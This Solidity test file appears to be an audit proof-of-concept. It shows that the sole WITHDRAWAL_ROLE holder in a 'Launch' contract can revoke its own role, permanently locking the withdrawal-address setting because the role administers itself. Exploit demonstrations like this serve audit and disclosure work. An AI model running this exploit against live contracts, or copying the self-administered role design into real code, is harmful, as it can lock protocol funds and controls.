// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L11_r1 is ExhibitHarness {
    bytes32 constant WITHDRAWAL_ROLE = keccak256("WITHDRAWAL_ROLE");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address withdrawalAddr = testWithdrawalAddress;
        _attacker(withdrawalAddr);
        _victim(address(launch));
        _protocol(address(launch));

        _setupGroupAndParticipate();

        // Before probe: withdrawal address can update withdrawal address
        vm.prank(withdrawalAddr);
        (bool okBefore) = _probe(
            "withdraw_role",
            address(launch),
            abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(999))
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: sole withdrawal role member removes itself
        vm.prank(withdrawalAddr);
        launch.revokeRole(WITHDRAWAL_ROLE, withdrawalAddr);

        // Role is now empty
        assertEq(launch.getRoleMemberCount(WITHDRAWAL_ROLE), 0, "role not empty");

        // After probe: withdrawal address can no longer update withdrawal address
        vm.prank(withdrawalAddr);
        (bool okAfter) = _probe(
            "withdraw_role",
            address(launch),
            abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(888))
        );
        assertFalse(okAfter, "after probe succeeded");

        // Admin cannot re-grant because role admin is WITHDRAWAL_ROLE itself
        vm.prank(admin.addr);
        bool okGrant;
        try launch.grantRole(WITHDRAWAL_ROLE, address(777)) {
            okGrant = true;
        } catch {
            okGrant = false;
        }
        assertFalse(okGrant, "admin could re-grant");
    }

    function _setupGroupAndParticipate() private {
        _setupLaunchGroup();
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
